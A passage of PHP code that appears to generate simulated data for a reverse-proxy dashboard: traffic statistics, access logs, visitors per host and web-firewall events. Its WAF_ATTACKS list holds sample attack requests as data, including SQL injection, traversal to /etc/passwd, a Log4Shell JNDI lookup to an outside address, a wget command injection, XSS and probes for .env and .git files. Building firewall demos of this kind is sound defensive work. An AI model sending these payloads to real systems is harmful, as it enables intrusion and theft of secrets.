        $hideBots = in_array($query['hide_bots'] ?? '', ['1', 'true'], true);
        $all = $this->sample();
        $rows = $this->filtered($host, $hideBots, self::excluded($query));
        $share = count($rows) / count($all);

        $bounds = $this->bucketBounds($range, $now);
        $bucketMs = ['1h' => 60_000, '24h' => 1_800_000, '7d' => 10_800_000, '30d' => 43_200_000][$range];
        $n = max(1, count($rows));
        $sh = fn (callable $test) => count(array_filter($rows, $test)) / $n;
        $s3 = $sh(fn ($x) => $x['status'] >= 300 && $x['status'] < 400);
        $s4 = $sh(fn ($x) => $x['status'] >= 400 && $x['status'] < 500);
        $s5 = $sh(fn ($x) => $x['status'] >= 500);
        $avgBytes = array_sum(array_column($rows, 'bytes')) / $n;
        $avgIn = array_sum(array_column($rows, 'bytes_in')) / $n;
        $outFrom = $now - self::OUTAGE_START * 1000;
        $outTo = $now - self::OUTAGE_END * 1000;
        $paperless = in_array($host, ['', 'paperless.muster.example'], true) ? 1.0 : 0.0;

        $series = [];
        for ($i = 0; $i + 1 < count($bounds); $i++) {
            [$start, $end] = [$bounds[$i], $bounds[$i + 1]];
            $h = fn (string $k) => self::hash01($k.$start.$host);
            $requests = (int) round($this->countBetween($start, $end) * $share);
            $outage = max(0, min($end, $outTo, $now) - max($start, $outFrom)) / 60_000;
            $failed = (int) round($outage * 9 * $paperless);
            $b = ['ts' => $start] + ($bucketMs >= 10_800_000 ? ['end' => $end] : []);
            $b['s3xx'] = (int) round($requests * $s3 * (0.8 + 0.4 * $h('3')));
            $b['s4xx'] = (int) round($requests * $s4 * (0.7 + 0.6 * $h('4')));
            $b['s5xx'] = (int) round($requests * $s5 * $h('5') * 2) + $failed;
            $b['requests'] = $requests + $failed;
            $b['s2xx'] = max(0, $b['requests'] - $b['s3xx'] - $b['s4xx'] - $b['s5xx']);
            $b['bytes'] = (int) round($requests * $avgBytes * (0.75 + 0.5 * $h('b')));
            $b['bytes_in'] = (int) round($requests * $avgIn * (0.5 + 1.0 * $h('i')));
            $series[] = $b;
        }
        $requests = array_sum(array_column($series, 'requests'));
        $bytes = array_sum(array_column($series, 'bytes'));
        $durations = array_column($rows, 'duration_ms');
        sort($durations);
        $ips = count(array_unique(array_column($rows, 'ip'))) / max(1, count(array_unique(array_column($all, 'ip'))));
        $visitors = (int) round(['1h' => 31, '24h' => 238, '7d' => 702, '30d' => 1966][$range] * $ips * (0.95 + 0.1 * self::hash01('v'.intdiv($now, 600_000))));

        $top = function (string $key, int $limit, ?callable $only = null) use ($rows, $requests, $bytes) {
            $counts = [];
            $sizes = [];
            foreach ($rows as $row) {
                if ($only !== null && ! $only($row)) {
                    continue;
                }
                $k = (string) $row[$key];
                $counts[$k] = ($counts[$k] ?? 0) + 1;
                $sizes[$k] = ($sizes[$k] ?? 0) + $row['bytes'];
            }
            arsort($counts);
            $n = max(1, count($rows));
            $allBytes = max(1, array_sum(array_column($rows, 'bytes')));
            $out = [];
            foreach (array_slice($counts, 0, $limit, true) as $k => $c) {
                $count = (int) round($c / $n * $requests);
                if ($count > 0) {
                    $out[] = ['key' => (string) $k, 'count' => $count, 'bytes' => (int) round($sizes[$k] / $allBytes * $bytes)];
                }
            }

            return $out;
        };
        $paths = array_map(fn ($row) => $row + ['p' => strtok($row['path'], '?') ?: '/'], $rows);

        return [
            'range' => $range, 'from' => $bounds[0], 'to' => $now, 'computed_at' => $now - ($range === '30d' ? 60_000 : 5000), 'bucket_ms' => $bucketMs,
            'requests' => $requests, 'visitors' => $visitors, 'bytes' => $bytes, 'bytes_in' => array_sum(array_column($series, 'bytes_in')),
            'upload_since' => $now - 160 * 86_400_000,
            'errors_4xx' => array_sum(array_column($series, 's4xx')), 'errors_5xx' => array_sum(array_column($series, 's5xx')),
            'bots' => (int) round($requests * $sh(fn ($x) => $x['is_bot'])),
            'avg_ms' => round(array_sum($durations) / max(1, count($durations)), 1),
            'p95_ms' => (float) ($durations[(int) floor(count($durations) * 0.95)] ?? 0),
            'series' => $series,
            'hosts' => $top('host', 10),
            'paths' => (function () use ($paths, $requests) {
                $counts = array_count_values(array_column($paths, 'path'));
                arsort($counts);
                $n = max(1, count($paths));

                return array_values(array_filter(array_map(fn ($k, $c) => ['key' => (string) $k, 'count' => (int) round($c / $n * $requests), 'bytes' => 0],
                    array_keys(array_slice($counts, 0, 10, true)), array_slice($counts, 0, 10, true)), fn ($x) => $x['count'] > 0));
            })(),
            'ips' => $top('ip', 10),
            'countries' => $top('country', 300),
            'clients' => $top('client', 10),
            'protos' => $top('proto', 6),
            'statuses' => $top('status', 10),
            'referers' => $top('referer', 10, fn ($row) => $row['referer'] !== ''),
        ];
    }

    /**
     * Bucket boundaries (UTC ms, count + 1) like PK95 Proxy: up to 30 minutes on the clock,
     * 3 and 12 hours from local midnight. The last bucket holds now.
     *
     * @return list<int>
     */
    private function bucketBounds(string $range, int $now): array
    {
        if (in_array($range, ['1h', '24h'], true)) {
            $bucket = $range === '1h' ? 60_000 : 1_800_000;
            $to = (intdiv($now, $bucket) + 1) * $bucket;
            $count = $range === '1h' ? 60 : 48;

            return array_map(fn ($i) => $to - ($count - $i) * $bucket, range(0, $count));
        }
        $hours = $range === '7d' ? 3 : 12;
        $count = $range === '7d' ? 56 : 60;
        $tz = Format::timezone();
        $local = Carbon::createFromTimestampMs($now, $tz);
        $start = $local->copy()->startOfDay()->addHours(intdiv($local->hour, $hours) * $hours);
        $bounds = [];
        for ($i = $count - 1; $i >= -1; $i--) {
            // wall-clock steps: on the days the clocks change a bucket is an hour shorter or longer
            $bounds[] = $start->copy()->subHours($i * $hours)->getTimestampMs();
        }

        return $bounds;
    }

    private function clients(array $query): array
    {
        $now = self::nowMs();
        $rows = $this->filtered((string) ($query['host'] ?? ''), in_array($query['hide_bots'] ?? '', ['1', 'true'], true));
        $total = $this->countBetween($now - 86_400_000, $now) * count($rows) / count($this->sample());
        $counts = [];
        $bots = [];
        foreach ($rows as $row) {
            $counts[$row['client']] = ($counts[$row['client']] ?? 0) + 1;
            $bots[$row['client']] = $row['is_bot'];
        }
        arsort($counts);
        $n = max(1, count($rows));

        return ['range' => '24h', 'from' => $now - 86_400_000, 'to' => $now, 'computed_at' => $now,
            'clients' => array_values(array_map(fn ($c, $k) => ['client' => (string) $k, 'count' => max(1, (int) round($c / $n * $total)), 'is_bot' => $bots[$k]],
                $counts, array_keys($counts)))];
    }

    // ---- access log ----------------------------------------------------------------------------

    private function requests(array $query): array
    {
        $now = self::nowMs();
        $limit = max(1, min(500, (int) ($query['limit'] ?? 100)));
        $to = isset($query['to']) && is_numeric($query['to']) ? min($now + 1, (int) $query['to']) : $now + 1;
        $from = isset($query['from']) && is_numeric($query['from']) ? max((int) $query['from'], $now - 31 * 86_400_000) : $now - 31 * 86_400_000;
        $host = (string) ($query['host'] ?? '');
        $status = (string) ($query['status'] ?? '');
        $ip = trim((string) ($query['ip'] ?? ''));
        $country = (string) ($query['country'] ?? '');
        $q = mb_strtolower(trim((string) ($query['q'] ?? '')));
        $hideBots = in_array($query['hide_bots'] ?? '', ['1', 'true'], true);
        $client = (string) ($query['client'] ?? '');
        $exclude = self::excluded($query);
        // exact filters of PK95 Proxy 1.10.2 (the keys of the stats top lists)
        $exact = array_filter(['proto' => (string) ($query['proto'] ?? ''), 'referer' => (string) ($query['referer'] ?? ''),
            'path' => (string) ($query['path'] ?? '')], fn ($v) => $v !== '');

        $out = [];
        $seen = 0;
        for ($m = intdiv($to - 1, 60_000); $m >= intdiv($from, 60_000) && count($out) < $limit && $seen < 60_000; $m--) {
            foreach (array_reverse($this->minuteRows($m)) as $row) {
                if ($row['ts'] > $now || $row['ts'] >= $to || $row['ts'] < $from) {
                    continue;
                }
                $seen++;
                $ok = ($host === '' || $row['host'] === $host)
                    && ($status === '' || (preg_match('/^[1-5]xx$/', $status) ? intdiv($row['status'], 100) === (int) $status[0] : (string) $row['status'] === $status))
                    && ($ip === '' || str_starts_with($row['ip'], $ip))
                    && ($country === '' || $row['country'] === $country)
                    && ($q === '' || str_contains(mb_strtolower($row['path']), $q))
                    && (! $hideBots || ! $row['is_bot'])
                    && ($client === '' || $row['client'] === $client)
                    && ! in_array($row['client'], $exclude, true)
                    && array_intersect_assoc($exact, $row) === $exact;
                if ($ok) {
                    unset($row['page']);
                    $out[] = $row;
                    if (count($out) >= $limit) {
                        break;
                    }
                }
            }
        }

        return $out;
    }

    // ---- page views per host and day -----------------------------------------------------------

    /** @return list<string> the last $days local dates, oldest first */
    private static function dates(int $days): array
    {
        $today = Carbon::now(Format::timezone())->startOfDay();

        return array_map(fn ($i) => $today->copy()->subDays($i)->format('Y-m-d'), range($days - 1, 0));
    }

    /** @return array{0: int, 1: int} start and end of a local day (ms) */
    private static function dayBounds(string $date): array
    {
        $start = Carbon::parse($date, Format::timezone())->startOfDay();

        return [$start->getTimestampMs(), $start->copy()->addDay()->getTimestampMs()];
    }

    /**
     * Shares of each Host header in the sample (without bots and the hidden clients).
     *
     * @param  list<string>  $exclude
     * @return array<string, array{requests: float, pages: float}>
     */
    private function hostShares(array $exclude): array
    {
        $all = count($this->sample());
        $out = [];
        foreach ($this->filtered('', true, $exclude) as $row) {
            $out[$row['host']]['requests'] = ($out[$row['host']]['requests'] ?? 0) + 1 / $all;
            $out[$row['host']]['pages'] = ($out[$row['host']]['pages'] ?? 0) + ($row['page'] ? 1 / $all : 0);
        }

        return $out;
    }

    /**
     * Page views, visitors and requests of a Host header on a local day.
     *
     * @param  array{requests: float, pages: float}  $share
     * @return array{pages: int, visitors: int, requests: int}
     */
    private function dayPoint(string $host, string $date, array $share): array
    {
        [$total, $full] = $this->dayTotal($date);
        $weekend = Carbon::parse($date)->isWeekend();
        $noise = fn (string $k) => 0.85 + 0.3 * self::hash01($k.$host.$date);
        $base = self::VISITORS[$host] ?? [2, 1];
        $requests = (int) round($total * $share['requests'] * $noise('r'));

        return [
            'pages' => (int) round($total * $share['pages'] * $noise('p')),
            'visitors' => $requests > 0 ? max(1, (int) round($base[$weekend ? 1 : 0] * $noise('v') * $full ** 0.5)) : 0,
            'requests' => $requests,
        ];
    }

    /**
     * Requests of a local day so far and how far the day has come (1 for past days).
     *
     * @return array{0: float, 1: float}
     */
    private function dayTotal(string $date): array
    {
        $key = $date.'|'.intdiv(self::nowMs(), 60_000);
        if (! isset($this->dayTotals[$key])) {
            [$start, $end] = self::dayBounds($date);
            $total = $this->countBetween($start, $end);
            $this->dayTotals[$key] = [$total, $end <= self::nowMs() ? 1.0 : min(1.0, $total / max(1.0, $total + $this->restOfDay($end)))];
        }

        return $this->dayTotals[$key];
    }

    /** Requests the rest of today would bring (for how far the day has come). */
    private function restOfDay(int $endMs): float
    {
        $sum = 0.0;
        for ($m = intdiv(self::nowMs(), 60_000) + 1; $m * 60_000 < $endMs; $m += 10) {
            $sum += $this->minuteCount($m) * 10;
        }

        return $sum;
    }

    private static function hostType(string $host): string
    {
        return match (true) {
            $host === '' => 'none',
            filter_var($host, FILTER_VALIDATE_IP) !== false => 'ip',
            isset(self::domainIds()[$host]) => 'configured',
            default => 'unknown',
        };
    }

    private function daily(array $query): array
    {
        $days = in_array((int) ($query['days'] ?? 7), [7, 30], true) ? (int) $query['days'] : 7;
        $dates = self::dates($days);
        $hosts = [];
        foreach ($this->hostShares(self::excluded($query)) as $host => $share) {
            $series = [];
            $total = ['pages' => 0, 'visitors' => 0, 'requests' => 0];
            foreach ($dates as $date) {
                $p = $this->dayPoint((string) $host, $date, $share);
                if ($p['requests'] === 0) {
                    continue;
                }
                $series[] = ['date' => $date] + $p + ['estimated' => false];
                foreach ($total as $k => $v) {
                    $total[$k] = $v + $p[$k];
                }
            }
            if ($series) {
                $hosts[] = ['host' => (string) $host, 'host_type' => self::hostType((string) $host), 'total' => $total, 'series' => $series];
            }
        }
        usort($hosts, fn ($a, $b) => $b['total']['pages'] <=> $a['total']['pages'] ?: $b['total']['requests'] <=> $a['total']['requests']);
        [$from] = self::dayBounds($dates[0]);

        return ['days' => $dates, 'from' => $from, 'to' => self::dayBounds(end($dates))[1], 'since_page_tracking' => Carbon::now(Format::timezone())->subDays(160)->format('Y-m-d'),
            'computed_at' => self::nowMs() - 20_000, 'hosts' => $hosts];
    }

    /** Who visited a host on a day: the visitors of dayPoint() with their page views. */
    private function visitors(array $query): array
    {
        $host = (string) ($query['host'] ?? '');
        $date = preg_match('/^\d{4}-\d{2}-\d{2}$/', (string) ($query['date'] ?? '')) ? (string) $query['date'] : Carbon::now(Format::timezone())->format('Y-m-d');
        $pagesOnly = ($query['pages_only'] ?? '1') !== '0';
        $exclude = self::excluded($query);
        $share = $this->hostShares($exclude)[$host] ?? ['requests' => 0.0, 'pages' => 0.0];
        $point = $this->dayPoint($host, $date, $share);
        [$start, $end] = self::dayBounds($date);
        $end = min($end, self::nowMs());
        $type = self::hostType($host);
        $r = self::rng('proxy-visitors-'.$host.$date);

        // who comes: the office and the employees for the company's services, scanners for the rest
        $people = [];
        if ($type === 'configured' && ! in_array($host, ['shop.muster.example', 'status.muster.example', 'cloud.muster.example'], true)) {
            foreach (self::LAN_PCS as $ip => [, $ua]) {
                $people[] = [$ip, 'LAN', $ua];
            }
            foreach (self::REMOTE as $ip => [$country, , $ua]) {
                $people[] = [$ip, $country, $ua];
            }
            $people = $r->shuffleArray($people);
            usort($people, fn ($a, $b) => ($a[1] === 'LAN' ? 0 : 1) <=> ($b[1] === 'LAN' ? 0 : 1));
        }
        if ($type !== 'configured' || $host === 'shop.muster.example') {
            foreach (self::SCANNERS as $ip => [$country, $ua]) {
                if (! self::classify($ua)[1]) {
                    $people[] = [$ip, $country, $ua];
                }
            }
            $people = $r->shuffleArray($people);
        }
        for ($k = 0; count($people) < $point['visitors']; $k++) {
            $people[] = ['192.0.2.'.(20 + $k % 90), self::EXTERNAL_COUNTRIES[$k % 25], [self::UA_CHROME, self::UA_SAFARI, self::UA_IPHONE, self::UA_ANDROID][$k % 4]];
        }
        $people = array_slice($people, 0, min(200, $point['visitors']));

        $routes = self::ROUTES[$host] ?? self::ROUTES['scan'];
        $weights = array_map(fn () => $r->getFloat(0.05, 1.0) ** 2, $people);
        $sum = max(0.001, array_sum($weights));
        $visitors = [];
        foreach ($people as $i => [$ip, $country, $ua]) {
            $pages = $type === 'configured' ? (int) round($point['pages'] * $weights[$i] / $sum) : 0;
            $requests = max($pages, (int) round($point['requests'] * $weights[$i] / $sum), 1);
            $lan = $country === 'LAN';
            $dayStart = $start + ($lan ? 7 * 3_600_000 : 0);
            $first = min($end - 60_000, $dayStart + $r->getInt(0, (int) max(1, ($end - $dayStart) * 0.7)));
            $last = min($end, $first + $r->getInt(60_000, 9 * 3_600_000));
            $last = max($first, $last);
            $candidates = array_values(array_filter($routes, fn ($x) => ! $pagesOnly || ($x[5] && $x[1] === 'GET' && $x[3] < 300) || $type !== 'configured'));
            $count = min($pagesOnly && $type === 'configured' ? $pages : $requests, 12);
            [$client] = self::classify($ua);
            $paths = [];
            for ($j = 0; $j < $count; $j++) {
                $route = self::pickRoute($r, $candidates ?: $routes);
                $paths[] = ['ts' => $first + (int) (($last - $first) * ($count > 1 ? $j / ($count - 1) : 0)), 'method' => $route[1],
                    'path' => strtr($route[2], ['{user}' => 'a.schmidt', '{n}' => (string) $r->getInt(120, 4890), '{token}' => self::SHARE_TOKENS[0],
                        '{icon}' => 'github.com', '{hash}' => 'a41f09c2d7']),
                    'status' => $route[3] === 304 ? 200 : $route[3], 'client' => $client,
                    'referer' => $j > 0 && $route[5] ? 'https://'.$host.'/' : ''];
            }
            $visitors[] = ['ip' => $ip, 'country' => $country, 'clients' => [$client], 'is_bot' => false, 'pages' => $pages, 'requests' => $requests,
                'first' => $first, 'last' => $last, 'paths' => $paths, 'paths_truncated' => ($pagesOnly ? $pages : $requests) > $count];
        }

        return ['host' => $host, 'host_type' => $type, 'date' => $date, 'from' => $start, 'to' => self::dayBounds($date)[1], 'estimated' => false,
            'computed_at' => self::nowMs() - 20_000, 'pages_only' => $pagesOnly, 'total_visitors' => $point['visitors'],
            'visitors_truncated' => $point['visitors'] > 200, 'visitors' => $visitors];
    }

    // ---- web firewall ----------------------------------------------------------------------------

    /** CRS hits: [weight, method, path, score, rules [id, msg, severity, target, paranoia, data], host ids (null = any)] */
    private const WAF_ATTACKS = [
        [5, 'GET', '/?id=1%27%20UNION%20SELECT%20NULL,NULL,NULL--', [
            [942100, 'SQL Injection Attack Detected via libinjection', 'critical', 'ARGS:id', 1, "Matched Data: 1'U found within ARGS:id: 1' UNION SELECT NULL,NULL,NULL--"],
            [942190, 'Detects MSSQL code execution and information gathering attempts', 'critical', 'ARGS:id', 1, ''],
        ], null],
        [5, 'GET', '/index.php?file=../../../../etc/passwd', [
            [930100, 'Path Traversal Attack (/../) or (/.. /)', 'critical', 'ARGS:file', 1, 'Matched Data: ../ found within ARGS:file: ../../../../etc/passwd'],
            [930120, 'OS File Access Attempt', 'critical', 'ARGS:file', 1, 'Matched Data: etc/passwd found within ARGS:file: ../../../../etc/passwd'],
            [932160, 'Remote Command Execution: Unix Shell Code Found', 'critical', 'ARGS:file', 1, ''],
        ], null],
        [3, 'GET', '/?x=${jndi:ldap://203.0.113.66:1389/a}', [
            [944150, 'Potential Remote Command Execution: Log4j / Log4shell', 'critical', 'ARGS:x', 1, 'Matched Data: ${jndi:ldap: found within ARGS:x'],
        ], null],
        [6, 'GET', '/', [
            [913100, 'Found User-Agent associated with security scanner', 'critical', 'REQUEST_HEADERS:User-Agent', 1, 'Matched Data: nuclei found within REQUEST_HEADERS:User-Agent'],
        ], null],
        [6, 'GET', '/.env', [
            [930130, 'Restricted File Access Attempt', 'critical', 'REQUEST_FILENAME', 1, 'Matched Data: /.env found within REQUEST_FILENAME: /.env'],
        ], null],
        [3, 'GET', '/.git/config', [
            [930130, 'Restricted File Access Attempt', 'critical', 'REQUEST_FILENAME', 1, 'Matched Data: /.git/ found within REQUEST_FILENAME: /.git/config'],
        ], null],
        [3, 'POST', '/cgi-bin/luci/;stok=/locale?form=country', [
            [932100, 'Remote Command Execution: Unix Command Injection', 'critical', 'ARGS:country', 1, 'Matched Data: ;wget found within ARGS:country'],
            [932105, 'Remote Command Execution: Unix Command Injection', 'critical', 'ARGS:country', 1, ''],
        ], null],
        [2, 'GET', '/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array', [
            [933160, 'PHP Injection Attack: High-Risk PHP Function Call Found', 'critical', 'ARGS:function', 1, 'Matched Data: call_user_func_array found within ARGS:function'],
            [933150, 'PHP Injection Attack: High-Risk PHP Function Name Found', 'critical', 'ARGS:function', 1, ''],
        ], null],
        [3, 'GET', '/search?term=%3Cscript%3Ealert(document.cookie)%3C/script%3E', [
            [941100, 'XSS Attack Detected via libinjection', 'critical', 'ARGS:term', 1, 'Matched Data: XSS data found within ARGS:term: <script>alert(document.cookie)</script>'],
            [941110, 'XSS Filter - Category 1: Script Tag Vector', 'critical', 'ARGS:term', 1, ''],
            [941160, 'NoScript XSS InjectionChecker: HTML Injection', 'critical', 'ARGS:term', 1, ''],
        ], [4]],
        [2, 'PROPFIND', '/', [
            [911100, 'Method is not allowed by policy', 'critical', 'REQUEST_METHOD', 1, 'Matched Data: PROPFIND found within REQUEST_METHOD'],
        ], [4, 6]],
        [2, 'GET', '/', [
            [920320, 'Missing User Agent Header', 'notice', 'REQUEST_HEADERS', 2, ''],
        ], null],
        // false alarms of the hosts that only detect
        [3, 'PUT', '/api/v1/repos/muster/website/contents/docs/setup.md', [
            [941160, 'NoScript XSS InjectionChecker: HTML Injection', 'critical', 'ARGS:json.content', 1, 'Matched Data: <details found within ARGS:json.content'],
        ], [3]],
        [3, 'GET', '/api/documents/?query=rechnung%20%26%20mahnung%20(2026)', [
            [942432, 'Restricted SQL Character Anomaly Detection (args): # of special characters exceeded (2)', 'warning', 'ARGS:query', 2, 'Matched Data: & found within ARGS:query'],
        ], [5]],
    ];

    /** hosts with the web firewall on (and traffic): id → weight */
    private const WAF_HOSTS = [1 => 30, 2 => 20, 3 => 12, 4 => 12, 5 => 8, 6 => 10, 7 => 8];

    /** One WAF hit per 7-minute slot, about a third of the slots. */
    private function wafEvent(int $slot): ?array
    {
        if (self::hash01('waf-'.$slot) > 0.36) {
            return null;
        }
        $r = self::rng('proxy-waf-'.$slot);
        $attack = self::pickRoute($r, self::WAF_ATTACKS);
        [, $method, $path, $rules, $hostIds] = $attack;
        $hostId = $hostIds !== null ? self::pickOne($r, $hostIds) : (int) self::pickKey($r, self::WAF_HOSTS);
        $falseAlarm = $hostIds !== null && in_array($hostId, [3, 5], true);
        if ($falseAlarm) {
            $ip = $hostId === 3 ? '198.51.100.92' : '198.51.100.41';
            $country = 'DE';
        } else {
            $ip = self::pickOne($r, array_keys(self::SCANNERS));
            $country = self::SCANNERS[$ip][0];
        }
        $out = [];
        $score = 0;
        $detection = 0;
        foreach ($rules as [$id, $msg, $severity, $target, $paranoia, $data]) {
            $points = ['critical' => 5, 'warning' => 3, 'notice' => 2][$severity];
            $detection += $points;
            $score += $paranoia <= 1 ? $points : 0;
            $out[] = ['id' => $id, 'msg' => $msg, 'severity' => $severity, 'target' => $target, 'paranoia' => $paranoia] + ($data !== '' ? ['data' => $data] : []);
        }
        if ($score >= 5) {
            $out[] = ['id' => 949110, 'msg' => 'Inbound Anomaly Score Exceeded (Total Score: '.$score.')', 'severity' => 'critical', 'target' => '', 'paranoia' => 0];
        }
        $mode = self::HOSTS[$hostId][5];

        return [
            'id' => $slot - 4_000_000, 'ts' => $slot * 420_000 + $r->getInt(0, 419_999), 'host_id' => $hostId, 'domain' => self::HOSTS[$hostId][0][0],
            'ip' => $ip, 'country' => $country, 'method' => $method, 'path' => $path, 'anomaly_score' => $score,
            'action' => $mode === 'block' && $score >= 5 ? 'block' : 'detect', 'rules' => $out,
            'detection_score' => $detection, 'min_paranoia' => min(array_column($rules, 4)), 'block_paranoia' => 1,
        ];
    }

    /** @return list<array<string, mixed>> hits between two moments (ms), newest first */
    private function wafEventsBetween(int $from, int $to): array
    {
        $out = [];
        for ($slot = intdiv($to, 420_000); $slot >= intdiv($from, 420_000); $slot--) {
            $e = $this->wafEvent($slot);
            if ($e !== null && $e['ts'] >= $from && $e['ts'] <= $to) {
                $out[] = $e;
            }
        }

        return $out;
    }

    private function wafEvents(array $query): array
    {
        $now = self::nowMs();
        $limit = max(1, min(500, (int) ($query['limit'] ?? 100)));
        $q = mb_strtolower(trim((string) ($query['q'] ?? '')));
        $out = [];
        for ($slot = intdiv($now, 420_000); $slot > intdiv($now - 30 * 86_400_000, 420_000) && count($out) < $limit; $slot--) {
            $e = $this->wafEvent($slot);
            if ($e === null || $e['ts'] > $now) {
                continue;
            }
            if ((($query['host'] ?? '') !== '' && (string) $e['host_id'] !== (string) $query['host'])
                || (($query['action'] ?? '') !== '' && $e['action'] !== $query['action'])
                || (($query['rule'] ?? '') !== '' && ! in_array((int) $query['rule'], array_column($e['rules'], 'id'), true))
                || (($query['ip'] ?? '') !== '' && ! str_starts_with($e['ip'], trim((string) $query['ip'])))
                || (($query['country'] ?? '') !== '' && $e['country'] !== $query['country'])
                || ($q !== '' && ! str_contains(mb_strtolower($e['path']), $q))) {
                continue;
            }
            $out[] = $e;
        }

        return $out;
    }

    private function wafStats(array $query): array
    {
        $now = self::nowMs();
        $to = isset($query['to']) && is_numeric($query['to']) ? min($now, (int) $query['to']) : $now;
        $from = isset($query['from']) && is_numeric($query['from']) ? max((int) $query['from'], $now - 31 * 86_400_000) : $now - 86_400_000;
        $events = array_filter($this->wafEventsBetween($from, $to), fn ($e) => ($query['host'] ?? '') === '' || (string) $e['host_id'] === (string) $query['host']);
        $rules = [];
        $hosts = [];
        $levels = ['1' => 0, '2' => 0, '3' => 0, '4' => 0];
        $bucket = $to - $from > 2 * 86_400_000 ? 86_400_000 : 3_600_000;
        $series = [];
        foreach ($events as $e) {
            foreach ($e['rules'] as $rule) {
                $rules[$rule['id']] ??= ['rule_id' => $rule['id'], 'msg' => $rule['msg'], 'count' => 0];
                $rules[$rule['id']]['count']++;
            }
            $hosts[$e['host_id']] ??= ['host_id' => $e['host_id'], 'domain' => $e['domain'], 'count' => 0];
            $hosts[$e['host_id']]['count']++;
            $levels[(string) $e['min_paranoia']]++;
            $b = intdiv($e['ts'], $bucket) * $bucket;
            $series[$b] ??= ['ts' => $b, 'hits' => 0, 'blocks' => 0];
            $series[$b]['hits']++;
            $series[$b]['blocks'] += $e['action'] === 'block' ? 1 : 0;
        }
        usort($rules, fn ($a, $b) => $b['count'] <=> $a['count'] ?: $a['rule_id'] <=> $b['rule_id']);
        usort($hosts, fn ($a, $b) => $b['count'] <=> $a['count']);
        ksort($series);

        return ['from' => $from, 'to' => $to, 'computed_at' => $now, 'hits' => count($events),
            'blocks' => count(array_filter($events, fn ($e) => $e['action'] === 'block')),
            'top_rules' => array_slice($rules, 0, 10), 'top_hosts' => array_slice($hosts, 0, 10),
            'bucket_ms' => $bucket, 'series' => array_values($series), 'hits_by_paranoia' => $levels];
    }

    private function wafStatus(): array
    {
        $hosts = [];
        foreach (self::HOSTS as $id => $h) {
            if ($h[1] === 'proxy') {
                $hosts[] = ['host_id' => $id, 'domain' => $h[0][0], 'mode' => $h[5], 'error' => ''];
            }
        }
        // the office (internal networks) does not go through the firewall: about the LAN share of today
        [$start] = self::dayBounds(Carbon::now(Format::timezone())->format('Y-m-d'));
        $lan = count(array_filter($this->sample(), fn ($row) => $row['country'] === 'LAN')) / count($this->sample());

        return ['module' => true, 'crs_version' => '4.25.0', 'coraza_version' => 'v2.6.2', 'rules_loaded' => true, 'error' => '', 'hosts' => $hosts,
            'bypassed_today' => (int) round($this->countBetween($start, self::nowMs()) * $lan * 0.8),
            'exception_targets' => ['ARGS', 'ARGS_NAMES', 'ARGS_GET', 'ARGS_POST', 'REQUEST_HEADERS', 'REQUEST_COOKIES', 'FILES']];
    }

    private function wafProfiles(): array
    {
        return [
            ['id' => 'nextcloud', 'label' => 'Nextcloud', 'version' => 'v1.8.1', 'description' => 'Ausschlüsse für Nextcloud: WebDAV, Dateien, Editoren, Kalender und Kontakte.'],
            ['id' => 'wordpress', 'label' => 'WordPress', 'version' => 'v1.2.0', 'description' => 'Ausschlüsse für WordPress: Beiträge und Seiten bearbeiten, Verwaltung, REST-API.'],
            ['id' => 'dokuwiki', 'label' => 'DokuWiki', 'version' => 'v1.0.0', 'description' => 'Ausschlüsse für DokuWiki: Seiten bearbeiten und Verwaltung.'],
            ['id' => 'drupal', 'label' => 'Drupal', 'version' => 'v1.0.0', 'description' => 'Ausschlüsse für Drupal: Inhalte bearbeiten und Verwaltung.'],
            ['id' => 'phpbb', 'label' => 'phpBB', 'version' => 'v1.0.0', 'description' => 'Ausschlüsse für phpBB: Beiträge schreiben und Verwaltung.'],
            ['id' => 'xenforo', 'label' => 'XenForo', 'version' => 'v1.0.0', 'description' => 'Ausschlüsse für XenForo: Beiträge schreiben und Verwaltung.'],
            ['id' => 'phpmyadmin', 'label' => 'phpMyAdmin', 'version' => 'v1.1.0', 'description' => 'Ausschlüsse für phpMyAdmin: SQL-Abfragen und Tabellen bearbeiten.'],
        ];
    }

    private function wafGroups(): array
    {
        $t = fn ($id, $label, $description, $kind = 'technology') => ['id' => $id, 'label' => $label, 'kind' => $kind, 'description' => $description];

        return [
            $t('php', 'PHP', 'Angriffe auf PHP-Anwendungen. Abschalten, wenn kein PHP hinter dem Host läuft.'),
            $t('java', 'Java', 'Angriffe auf Java-Anwendungen (Deserialisierung, Expression Language).'),
            $t('nodejs', 'Node.js und JavaScript', 'Angriffe auf Node.js (Prototype Pollution, serverseitiges JavaScript).'),
            $t('shell', 'Shell', 'Befehle für Unix-Shells in Parametern.'),
            $t('ruby', 'Ruby', 'Angriffe auf Ruby-Anwendungen.'),
            $t('windows', 'Windows und IIS', 'Angriffe auf Windows, IIS, ASP.NET und PowerShell.'),
            $t('unix', 'Unix', 'Unix-Befehle und -Dateien (etwa /etc/passwd).'),
            $t('internet-explorer', 'Internet Explorer', 'XSS-Muster, die nur alte Internet-Explorer-Versionen ausführen.'),
            $t('sqli', 'SQL-Injection', 'Eingeschleuste SQL-Befehle.', 'attack'),
            $t('xss', 'Cross-Site-Scripting', 'Eingeschleustes HTML und JavaScript.', 'attack'),
            $t('rce', 'Befehlsausführung', 'Versuche, Befehle auf dem Server auszuführen.', 'attack'),
            $t('lfi', 'Lokale Dateien', 'Zugriff auf lokale Dateien, Path Traversal.', 'attack'),
            $t('rfi', 'Entfernte Dateien', 'Einbinden entfernter Dateien über URLs.', 'attack'),
            $t('fixation', 'Session Fixation', 'Vorgegebene Sitzungs-IDs in Anfragen.', 'attack'),
            $t('protocol', 'Protokoll', 'Verstöße gegen HTTP: Methoden, Content-Types, Endungen, Grenzwerte, fehlerhafte Header.', 'attack'),
            $t('php-injection', 'PHP-Injection', 'Eingeschleuster PHP-Code.', 'attack'),
            $t('java-injection', 'Java-Injection', 'Eingeschleuster Java-Code.', 'attack'),
            $t('generic-injection', 'Allgemeine Injection', 'Allgemeine Code-Injection (etwa Template- oder Ausdruckssprachen).', 'attack'),
            $t('ssrf', 'SSRF', 'Server-Side Request Forgery über interne Adressen.', 'attack'),
            $t('ssti', 'Template-Injection', 'Server-Side Template Injection.', 'attack'),
            $t('multipart', 'Multipart', 'Manipulierte Multipart-Header bei Uploads.', 'attack'),
            $t('scanner', 'Scanner', 'Bekannte Sicherheitsscanner am User-Agent.', 'attack'),
            $t('deprecated-header', 'Veraltete Header', 'Veraltete oder gefährliche Header.', 'attack'),
        ];
    }

    private static function limitDefaults(): array
    {
        return [
            'allowed_methods' => ['GET', 'HEAD', 'POST', 'OPTIONS'],
